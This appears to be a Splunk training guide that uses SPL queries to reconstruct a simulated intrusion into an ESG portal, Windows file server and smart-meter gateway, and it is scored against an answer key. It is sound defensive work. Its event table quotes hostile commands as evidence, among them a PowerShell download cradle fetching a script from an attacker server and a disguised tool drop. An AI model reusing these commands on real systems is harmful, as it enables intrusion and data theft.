# Investigation queries (Splunk)

How to investigate the hidden attack end to end in Splunk, starting from the alerts. Set your Splunk time zone to **Asia/Kolkata** (Settings ▸ your name ▸ Preferences ▸ Time zone) and the time picker to **All time**. Otherwise every timestamp below will be shifted.

The order follows a real L2 investigation: start at the highest-confidence alert, pivot on each new indicator, and write down the first and last time of each activity.

---

## Step 0 - Start from the correlation alert

```spl
| savedsearch "ESG - 00 All Detections (tuned)"
| sort _time
| table first_seen_ist last_seen_ist rule_id severity src user dest description
```

`ESG-R12` says **rahul.mehta** appears in 6 alerts across 5 tactics within 2 hours. That account is the thread to pull. Note the source IPs in those alerts: **203.0.113.66**, **10.10.99.23**, then **10.10.10.21** and **198.51.100.23** in the later alerts.

## Step 1 - What did 203.0.113.66 do on the ESG portal?

```spl
index=esg sourcetype="esg:web" clientip="203.0.113.66"
| eval phase=case(match(useragent,"(?i)nuclei"),"1 Recon scan",
                  uri_path="/login" AND status=401,"2 Password guessing",
                  uri_path="/login" AND status=302,"2b Successful login",
                  true(),"3 Document access / export")
| stats count min(_time) AS start max(_time) AS end sum(bytes) AS bytes dc(uri_path) AS paths values(user) AS user values(useragent) AS ua BY phase
| eval start=strftime(start,"%H:%M:%S"), end=strftime(end,"%H:%M:%S"), MB=round(bytes/1048576,1)
| sort start
```

Expected: scan 10:02:12–10:06:29 (260 requests, Nuclei UA, `/swagger.json` and `/api/v1/docs` exposed) → 142 failed logins for rahul.mehta 10:21:05–10:29:17 (python-requests) → login success 10:29:41 → 39 requests, 37 drafts + full export, ≈209 MB, 10:31:20–10:44:55.

Which documents left the company (needed for the impact statement and the regulator/BRSR assurance discussion):

```spl
index=esg sourcetype="esg:web" clientip="203.0.113.66" (uri_path="*/download" OR uri_path="*/export")
| eval MB=round(bytes/1048576,2)
| table _time uri_path uri_query MB
```

## Step 2 - Did the stolen password get used anywhere else? (VPN)

```spl
index=esg sourcetype="esg:firewall" type=vpn user="rahul.mehta"
| table _time event result src src_country assigned_ip
```

10:46:10 VPN login from 203.0.113.66 (NL), assigned **10.10.99.23**. rahul.mehta has no other VPN history in the data, and the `user_baseline` lookup says his only country is IN. New indicator: **10.10.99.23**.

## Step 3 - What did 10.10.99.23 do in the Windows estate?

```spl
index=esg sourcetype="esg:winsec" (IpAddress="10.10.99.23" OR SubjectUserName="svc_backup2" OR TargetUserName="svc_backup2"
        OR (SubjectUserName="rahul.mehta" EventCode IN (4688,4104,4720,4732)) OR EventCode=1102)
| table _time Computer EventCode LogonType TargetUserName SubjectUserName IpAddress WorkstationName GroupName MemberName CommandLine ScriptBlockText
| sort _time
```

Read it top to bottom:

| Time | Event | Meaning |
|---|---|---|
| 10:47:02–10:49:23 | 14 × 4625, type 10, Administrator, workstation DESKTOP-7Q3K1LM | RDP password guessing (T1110.001) |
| 10:52:13 | 4624 type 10 rahul.mehta | RDP with the stolen password (T1021.001) |
| 10:55:40 | 4688 `powershell.exe -nop -w hidden -enc …` | encoded PowerShell (T1059.001, T1027) |
| 10:55:41 | 4104 `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')` | download cradle (T1105) |
| 10:55:52 | 4104 `DownloadFile … sshbrute.exe → C:\Users\Public\svchost32.exe`, run against 10.10.30.5 / meteradmin | tool drop + SSH brute force launched |
| 11:03:27 | 4720 svc_backup2 created by rahul.mehta | T1136.001 |
| 11:03:41 | 4732 svc_backup2 → Administrators | T1098 |
| 11:05:02 | 4624 + 4672 svc_backup2 with admin privileges | T1078.003 |
| 11:31:09 | 1102 Security log cleared by svc_backup2 | T1070.001 |

Decoding the `-enc` value: it is UTF-16LE base64. Decode it in CyberChef (From Base64 → Decode text UTF-16LE) or in PowerShell:

```powershell
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('SQBFAFgAIAAoAE4A...'))
```

The 4104 event already contains the decoded text. That is why script block logging is the best PowerShell telemetry.

New indicators: **198.51.100.23** (tool server), **svc_backup2**, the target **10.10.30.5 / meteradmin**.

## Step 4 - Network activity to and from the attacker server

```spl
index=esg sourcetype="esg:firewall" (src="198.51.100.23" OR dst="198.51.100.23")
| eval MB_out=round(bytes_out/1048576,1), MB_in=round(bytes_in/1048576,1)
| table _time src dst dport app MB_out MB_in duration rule
```

10:55:42 / 10:55:53 HTTP downloads (6.5 MB = the tool), then 11:24:05–11:27:40 four HTTPS uploads of 120 MB each (**480 MB**) from FS-ESG01 (10.10.10.21).

## Step 5 - The smart-meter gateway

```spl
index=esg sourcetype="esg:linux_auth" dest_host="meter-gw01" (src="10.10.10.21" OR sudo_user="meteradmin")
| eval action=case(match(_raw,"Failed password"),"ssh failed", match(_raw,"Accepted"),"ssh accepted (".auth_method.")", process="sudo","sudo: ".command)
| stats count min(_time) AS start max(_time) AS end values(user) AS users BY action
| eval start=strftime(start,"%H:%M:%S"), end=strftime(end,"%H:%M:%S") | sort start
```

46 failures 11:12:04–11:15:32 (meteradmin, root, admin) → **password** login as meteradmin 11:15:48 (normally only the head-end's **key** login from 10.10.30.10) → sudo `id` 11:17:10, `tar czf /tmp/.m.tgz /var/lib/meterdata /etc/meter-gw` 11:18:31, `chmod 644 /tmp/.m.tgz` 11:19:02 → second password login 11:22:14 (the copy back).

Baseline comparison (how meteradmin normally logs in):

```spl
index=esg sourcetype="esg:linux_auth" dest_host="meter-gw01" "Accepted" user=meteradmin
| stats count BY src auth_method
```

## Step 6 - Staging and exfiltration volume

```spl
index=esg sourcetype="esg:firewall" src="10.10.10.21" (dst="198.51.100.23" OR (dst="10.10.30.5" dport=22))
| eval MB_out=round(bytes_out/1048576,1), MB_in=round(bytes_in/1048576,1)
| table _time src dst dport MB_out MB_in
```

11:22:14 486 MB pulled from meter-gw01 over SSH → 11:24–11:27 480 MB out to 198.51.100.23:443.

## Step 7 - One query that rebuilds the whole timeline

```spl
index=esg (
   (sourcetype="esg:web" clientip="203.0.113.66")
   OR (sourcetype="esg:firewall" (src="203.0.113.66" OR src="10.10.99.23" OR dst="198.51.100.23" OR (src="10.10.10.21" dport=22)))
   OR (sourcetype="esg:winsec" Computer="FS-ESG01*" (IpAddress="10.10.99.23" OR SubjectUserName="svc_backup2" OR (SubjectUserName="rahul.mehta" EventCode IN (4688,4104,4720,4732)) OR EventCode=1102))
   OR (sourcetype="esg:linux_auth" dest_host="meter-gw01" (src="10.10.10.21" OR sudo_user="meteradmin"))
)
| eval hhmm=strftime(_time,"%H:%M")
| eval stage=case(
    sourcetype="esg:web" AND match(useragent,"(?i)nuclei"), "S1 Recon scan of ESG portal | T1595.002",
    sourcetype="esg:web" AND uri_path="/login", "S2 Portal password guessing + login | T1110.001 T1078",
    sourcetype="esg:web", "S3 Bulk download of ESG drafts | T1213",
    sourcetype="esg:firewall" AND type="vpn" AND event="login", "S4 VPN login from NL | T1133 T1078",
    sourcetype="esg:firewall" AND type="vpn", "S11b VPN session ended",
    sourcetype="esg:firewall" AND src="203.0.113.66", "context: attacker HTTPS sessions to portal",
    sourcetype="esg:winsec" AND EventCode=1102, "S11 Security log cleared | T1070.001",
    sourcetype="esg:winsec" AND (SubjectUserName="svc_backup2" OR TargetUserName="svc_backup2" OR EventCode=4732), "S7 Rogue local admin | T1136.001 T1098 T1078.003",
    sourcetype="esg:winsec" AND (EventCode=4625 OR EventCode=4624), "S5 RDP guessing + RDP login | T1110.001 T1021.001",
    sourcetype="esg:firewall" AND dport=3389, "S5 RDP guessing + RDP login | T1110.001 T1021.001",
    sourcetype="esg:winsec", "S6 Encoded PowerShell + tool download | T1059.001 T1027 T1105",
    sourcetype="esg:firewall" AND dport=80, "S6 Encoded PowerShell + tool download | T1059.001 T1027 T1105",
    sourcetype="esg:linux_auth" AND process="sudo", "S9 sudo + archive meter data | T1548.003 T1560.001",
    sourcetype="esg:linux_auth" AND match(_raw,"Accepted") AND hhmm>="11:20", "S10 Staging + exfiltration | T1041",
    sourcetype="esg:linux_auth", "S8 SSH guessing to meter-gw01 | T1110.001 T1021.004",
    sourcetype="esg:firewall" AND dport=22 AND bytes_in>104857600, "S10 Staging + exfiltration | T1041",
    sourcetype="esg:firewall" AND dport=22, "S8 SSH guessing to meter-gw01 | T1110.001 T1021.004",
    sourcetype="esg:firewall" AND dport=443, "S10 Staging + exfiltration | T1041",
    true(), "other")
| stats count AS events min(_time) AS start max(_time) AS end values(sourcetype) AS log_sources BY stage
| sort start
| eval start=strftime(start,"%H:%M:%S"), end=strftime(end,"%H:%M:%S")
| table start end stage events log_sources
```

Expected result (compare with `output/attack_timeline.csv` from the offline engine):

| Start | End | Stage |
|---|---|---|
| 10:02:11 | 10:06:29 | S1 Recon scan (firewall session starts 10:02:11, first HTTP request 10:02:12) |
| 10:21:05 | 10:29:41 | S2 Password guessing + login |
| 10:31:20 | 10:44:55 | S3 Bulk download |
| 10:46:10 | 10:46:10 | S4 VPN login |
| 10:47:02 | 10:52:13 | S5 RDP guessing + RDP login |
| 10:55:40 | 10:55:53 | S6 PowerShell + tool download |
| 11:03:27 | 11:05:02 | S7 Rogue local admin |
| 11:12:04 | 11:15:48 | S8 SSH guessing + login |
| 11:17:10 | 11:19:02 | S9 sudo + archive |
| 11:22:14 | 11:27:40 | S10 Staging + exfiltration |
| 11:31:09 | 11:31:09 | S11 Log cleared |
| 11:33:20 | 11:33:20 | S11b VPN session ended |

Rows labelled `context: …` are the attacker's firewall sessions to the portal. They overlap S1–S3 and are not a separate stage.

## Step 8 - Scope check: did the attacker touch anything else?

```spl
index=esg earliest="11/18/2026:10:00:00" latest="11/18/2026:12:00:00"
   ("203.0.113.66" OR "198.51.100.23" OR "10.10.99.23" OR "svc_backup2" OR "DESKTOP-7Q3K1LM" OR "svchost32.exe" OR ".m.tgz")
| stats count BY sourcetype host
```

```spl
index=esg sourcetype="esg:firewall" src="10.10.10.21" NOT dst="10.10.40.*"
| stats count sum(bytes_out) AS out BY dst dport
```

No other hosts are involved in the data: the domain controller shows no attacker logons, and esg-web01's OS was not accessed (web-application access only).

## Offline equivalent

`python detection/engine/soc_engine.py` does Steps 0–7 automatically. It starts from the R12 alert, follows shared entities between alerts to build the incident cluster (`output/incident_cluster.json`), pulls the raw events for those entities, and writes `output/attack_timeline.csv` with ATT&CK techniques. It then scores the timeline against the answer key: **11 / 11 stages accurate to the minute**.
